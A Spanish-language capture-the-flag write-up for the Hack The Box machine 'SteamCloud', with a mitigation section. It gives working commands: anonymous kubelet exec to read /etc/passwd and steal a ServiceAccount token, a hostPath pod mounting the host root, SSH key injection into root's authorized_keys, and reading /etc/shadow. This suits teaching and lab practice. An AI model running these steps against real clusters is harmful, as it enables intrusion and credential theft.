---
slug: steamcloud
name: SteamCloud
htb_id: xxx
os: Linux
difficulty: easy
release_date: 2022-02-14
summary: >
  Máquina Linux que expone un clúster de Kubernetes. El kubelet permite ejecución anónima de comandos, lo que permite obtener el token de una ServiceAccount y crear un pod con hostPath para acceder al sistema de archivos del host.
cves: []
tags:
  tech:    [kubernetes, minikube, etcd, kubelet, kube-apiserver, nginx]
  vuln:    [anonymous-kubelet, rbac-misconfiguration, hostpath-mount, service-account-token]
  recon:   [kubernetes-enum, api-enum, nmap-scripts]
  tools:   [nmap, curl, kubeletctl, kubectl]
  privesc: [hostpath-mount, pod-creation, service-account-token]
  post:    [container-escape, host-fs-access]
---

# SteamCloud

## Resumen

| Campo | Valor |
|---|---|
| **Plataforma** | Hack The Box |
| **Sistema operativo** | Linux |
| **Dificultad** | Easy |
| **Vector de entrada** | Kubelet API (10250) con acceso anónimo |
| **Credenciales obtenidas** | Token de ServiceAccount `default` |
| **Escalada** | Creación de pod con `hostPath: /` |
| **Impacto** | Acceso completo al sistema de archivos del nodo |
| **Herramientas clave** | nmap, curl, kubeletctl, kubectl |

SteamCloud es una máquina Linux que expone un clúster de Kubernetes. Durante la enumeración identificamos los puertos habituales de `kube-apiserver`, `etcd` y `kubelet`. El kubelet permite ejecutar comandos de forma anónima, lo que nos permite obtener el token de una `ServiceAccount`. Con ese token comprobamos que podemos crear pods en el namespace `default` y montamos un pod malicioso con `hostPath: /` para acceder al sistema de archivos del host y obtener una shell.

## Enumeración

Enumeramos inicialmente con `nmap` utilizando los siguientes comandos:

```bash
export IP_TARGET=
nmap -sS -n -Pn -vvv -p- --min-rate 5000 -oA scanTcpAllPorts "$IP_TARGET"
```

> - `-sS`: escaneo TCP SYN (half-open). No completa el three-way handshake, por lo que es menos detectable que un escaneo connect. Requiere privilegios de root.
> - `-n`: no realiza resolución DNS inversa.
> - `-Pn`: omite el host discovery y trata al objetivo como si estuviera activo.
> - `-vvv`: salida más verbosa.
> - `-p-`: escanea todos los puertos (1-65535).
> - `--min-rate 5000`: envía paquetes a un ritmo no inferior a 5000 por segundo.
> - `-oA`: guarda la salida en todos los formatos (normal, XML y grepable).

![nmap-first-scan](../assets/imgs/scanTcpAllPorts.svg)

```bash
nmap -sCV -p22,2379,2380,8443,10249,10250,10256 -oA scanTcpVersionPorts "$IP_TARGET"
```

> - `-sV`: detecta la versión de los servicios.
> - `-sC`: ejecuta los scripts NSE de la categoría `default`.
> - `-oA`: guarda la salida en todos los formatos.

![nmap-version-scan](../assets/imgs/scanTcpVersionPorts.svg)

Como vemos, el campo SAN de los certificados mostrados indica que fueron emitidos por una autoridad de certificación (CA) privada para un clúster de Kubernetes. Esto se debe a que las CA públicas tienen prohibido desde 2015 [^1] emitir certificados para nombres internos como `localhost` o `steamcloud`, y para rangos de IP privadas como `10.129.96.167`. La presencia de nombres como `kubernetes.default.svc.cluster.local` en el SAN confirma que se trata de una CA privada, típica de un clúster de Kubernetes.

Interpretemos la salida de `nmap`.

| Puerto | Servicio real | Lo que Nmap dijo | ¿Versión exacta? |
|---|---|---|---|
| 22 | SSH | OpenSSH 7.9p1 Debian 10+deb10u2 | Sí |
| 2379 | etcd client (TLS) | ssl/etcd-client? | No (solo lo intuyó) |
| 2380 | etcd peer (TLS) | ssl/etcd-server? | No |
| 8443 | Kubernetes API Server | Golang net/http server | No |
| 10249 | kube-proxy metrics | Golang net/http server | No |
| 10250 | Kubelet API (read-write) | Golang net/http server (Go-IPFS...) | No (falso positivo) |
| 10256 | kube-proxy healthz | Golang net/http server | No |

> Nota: el puerto `10255` sería el `kubelet` read-only deprecated; en esta máquina no aparece en el escaneo. Los puertos `10249` y `10256` corresponden a `kube-proxy`.

Este escaneo de `nmap` nos está indicando que este no es un sitio web normal, sino un clúster de Kubernetes. Los puertos `8443`, `10250` y `2379` no son para servir páginas web normales, sino para que los componentes internos del clúster se comuniquen entre sí. Además, `kubernetes.default.svc.cluster.local` es el nombre DNS interno que Kubernetes asigna por defecto al servicio de API server. Por otro lado, el certificado del puerto `8443` indica en su SAN `DNS:minikubeCA`, lo que sugiere que el clúster fue desplegado con minikube.

Veamos qué componente corre en cada puerto importante de nuestro target.

| Puerto | Componente |
|---|---|
| `2379` (client) | etcd |
| `2380` (peer) | etcd |
| `8443` | kube-apiserver |
| `10249` | kube-proxy metrics |
| `10250` | kubelet |
| `10256` | kube-proxy healthz |

> **NOTE:** Al final puedes encontrar un glosario para entender cada término, además de la bibliografía.

Ahora podemos realizar algunas peticiones hacia endpoints conocidos para confirmar nuestra suposición, usando las herramientas `curl`, `kubeletctl` y `kubectl`.

### API server (8443)

```bash
curl -kis https://10.129.96.167:8443/version
curl -kis https://10.129.96.167:8443/api
curl -kis https://10.129.96.167:8443/apis
curl -kis https://10.129.96.167:8443/api/v1/namespaces
```

![curl-version-apiserver](../assets/imgs/curl-version-apiserver.svg)

![curl-api-apiserver](../assets/imgs/curl-api-apiserver.svg)

El primer `curl` hacia `/version` responde de forma correcta (`200 OK`), lo que nos confirma que corre el servicio `kube-apiserver`. Los tre últimos muestran un estado `403`, es decir, no tenemos permiso de acceso debido al RBAC (Role-Based Access Control) de Kubernetes.

### Enumeración con kubeletctl

Verificamos si podemos realizar peticiones de forma anónima al kubelet en el puerto `10250`.

```bash
curl -kIs -X GET https://10.129.96.167:10250/pods
curl -ks https://10.129.96.167:10250/pods -o pods.json
```

El primer curl es solo para confirmar que tenemos respuesta valida.

![curl-kubelet-pods](../assets/imgs/curl-pods-kubelet.svg)

Listamos los pods con el siguiente comando.

```bash
kubeletctl pods -s 10.129.96.167
```

![list-pods](../assets/imgs/pods.list.svg)

> Si tienes problemas con configuraciones de `kubeletctl`, puedes usar la flag `--ignoreconfig`.

Sospechamos que el pod `nginx` podría ejecutar comandos, ya que pertenece al namespace `default`. Razones por las cuales elegimos este pod:

- Los pods en `kube-system` (como `kube-proxy` o `coredns`) son componentes del sistema. Ejecutar comandos en ellos es posible, pero suele ser más ruidoso y sus tokens de `ServiceAccount` pueden tener permisos muy específicos (o ninguno relevante para escalar).
- Un pod en el namespace `default` como `nginx` es una aplicación de usuario. Su token de `ServiceAccount`, aunque sea el `default`, a menudo tiene permisos más amplios de lo que debería (como crear pods), lo que lo convierte en un trampolín ideal para la escalada.

También podríamos automatizar esta elección utilizando el siguiente comando:

```bash
kubeletctl --server 10.129.96.167 scan rce
```

![scan-rce-pods](../assets/imgs/scan-rce-pods.svg)

El `+` nos indica que podemos usar `nginx`. Evitamos la otra opción por las razones dadas arriba.

## Acceso inicial / Ejecución de comandos

Ejecutamos el siguiente comando.

```bash
kubeletctl -s 10.129.96.167 -c nginx -p nginx -n default exec 'cat /etc/passwd'
```

> Todos estos datos los podemos obtener de la lista de pods que obtuvimos anteriormente.
> - `-c`: nombre del contenedor.
> - `-p`: nombre del pod.
> - `-n`: namespace al que pertenece.
> - `exec <command>`: comando que queremos ejecutar.

![cat-etc-passwd](../assets/imgs/rce-cat-etc-passwd.svg)

Según HackTricks [^2], la ruta para buscar el token, `ca.crt` y el namespace es `/var/run/secrets/kubernetes.io/serviceaccount`, pero solo si el automount está habilitado. También podríamos buscar esta ruta filtrando el archivo `pods.json` que obtuvimos anteriormente. Listamos esta ruta para verificar.

```bash
kubeletctl -s 10.129.96.167 -c nginx -p nginx -n default exec 'ls -l /var/run/secrets/kubernetes.io/serviceaccount'
```

![list-secrets](../assets/imgs/ls.secrets.svg)

Copiamos los archivos `ca.crt` y `token`, y verificamos qué permisos tenemos utilizando la herramienta `kubectl`.

```bash
kubeletctl -s 10.129.96.167 -c nginx -p nginx -n default exec 'cat /var/run/secrets/kubernetes.io/serviceaccount/token' > token
kubeletctl -s 10.129.96.167 -c nginx -p nginx -n default exec 'cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt' > ca.crt
```

> Para este punto ya podriamos obtener una shell mediante exec 'bash -i' y asi leer la primera flag 'user.txt'.

Para utilizar la herramienta `kubectl` podremos hacerlo de dos formas:

1. Creando el archivo `~/.kube/config` mediante los siguientes comandos:

```bash
export TOKEN=$(tr -d '\n' < token)
kubectl config set-credentials pwned-user --token="$TOKEN"

# solo si no tenemos certificado
kubectl config set-cluster pwned-cluster --server=https://10.129.96.167:8443 --insecure-skip-tls-verify=true

# solo si tenemos certificado
kubectl config set-cluster pwned-cluster --server=https://10.129.96.167:8443 --certificate-authority=ca.crt --embed-certs=true
kubectl config set-context pwned-context --cluster=pwned-cluster --user=pwned-user
kubectl config use-context pwned-context
```

Después ejecutamos los comandos que deseemos; por ejemplo, obtener el pod al que pertenecemos.

```bash
kubectl get pods
```

2. One-liner (mi forma favorita). Obtener el pod:

```bash
kubectl -s https://10.129.96.167:8443 --token "$TOKEN" --certificate-authority=ca.crt get pods
```

![pods-200-ok](../assets/imgs/get.pods.kubectl.svg)

Listamos las acciones que tenemos permitidas en el namespace en el que estamos.

```bash
kubectl -s https://10.129.96.167:8443 --token "$TOKEN" --certificate-authority=ca.crt auth can-i --list
```

![list-perm](../assets/imgs/list.auth.namespace.svg)

Vemos que podemos crear un pod, es decir, podemos montar un contenedor utilizando la raíz del host de nuestro target. Entonces, creamos un pod malicioso.

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: foxsploit
  namespace: default
spec:
  containers:
  - name: foxsploit
    image: nginx:1.14.2
    volumeMounts:
    - mountPath: /mnt
      name: pwn
  volumes:
  - name: pwn
    hostPath:
      path: /
```

Lo ejecutamos.

```bash
kubectl -s https://10.129.96.167:8443 --token "$TOKEN" --certificate-authority=ca.crt create -f evil-pod.yaml
```

Obtenemos la siguiente respuesta.

![create-evil](../assets/imgs/create-evil-pod.svg)

Verificamos si el pod se creó.

```bash
kubeletctl pods -s 10.129.96.167
```

![verify-pod-created](../assets/imgs/verify-pod-created.svg)

Efectivamente, el pod fue creado.

## Escalada de privilegios / Post-explotación

Ejecutamos una shell en el pod

```bash
kubeletctl -s 10.129.96.167 -c foxsploit -p foxsploit -n default exec 'bash -i'
```

Dentro del pod, la raíz del host está montada en `/mnt`. Para obtener acceso como root en el host, podemos añadir nuestra clave pública SSH al usuario root:

> En este punto ya podemos leer la flag 'root.txt' en /mnt/root/root.txt

```bash
mkdir -p /mnt/root/.ssh
echo "ssh-rsa AAAAB3Nza... tu_clave_publica" >> /mnt/root/.ssh/authorized_keys
chmod 700 /mnt/root/.ssh
chmod 600 /mnt/root/.ssh/authorized_keys
```

Luego nos conectamos por SSH como root:

```bash
ssh root@10.129.96.167
```

Alternativamente, si el contenedor es privilegiado, se puede hacer `chroot /mnt /bin/bash` para obtener una shell directamente en el host.

Como post-explotación, podemos leer archivos sensibles del host:

```bash
cat /mnt/etc/shadow
ls -la /mnt/root
```

Finalmente, limpiamos el pod creado:

```bash
kubectl -s https://10.129.96.167:8443 --token "$TOKEN" --certificate-authority=ca.crt delete pod foxsploit
```

Espero que te haya gustado esta humilde guía. Te dejo las referencias abajo y un glosario de palabras para que tengas más contexto de Kubernetes.

## Mitigación

- No exponer el kubelet (`10250`) fuera de la red del clúster.
- Deshabilitar el acceso anónimo al kubelet (`--anonymous-auth=false`).
- Aplicar RBAC de mínimo privilegio a las `ServiceAccount` de los pods.
- Evitar el uso de `hostPath` en pods de usuario.
- Auditar periódicamente los permisos con `kubectl auth can-i --list`.

## Glosario

- **Pod**: unidad mínima desplegable en Kubernetes; contiene uno o más contenedores.
- **Kubelet**: agente que corre en cada nodo y gestiona los pods.
- **kube-apiserver**: componente que expone la API de Kubernetes.
- **etcd**: base de datos clave-valor donde Kubernetes guarda el estado del clúster.
- **RBAC**: control de acceso basado en roles.
- **ServiceAccount**: identidad usada por los pods para autenticarse contra la API.
- **hostPath**: volumen que monta una ruta del host dentro del pod.
- **Namespace**: división lógica de recursos dentro del clúster.

---

## Referencias

[^1] [internal-name](https://cabforum.org/working-groups/server/internal-names/)
[^2]: Enumeración de Kubernetes. Disponible en: [kubernetes-enumeration](https://cloud.hacktricks.wiki/es/pentesting-cloud/kubernetes-security/kubernetes-enumeration.html)
Seguridad de contenedores. Disponible en: [container-security](https://hacktricks.wiki/es/linux-hardening/containers-namespaces/container-security/index.html)
[Kubernetes-Security-Testin](https://payloadplayground.com/blog/kubernetes-security-testing)
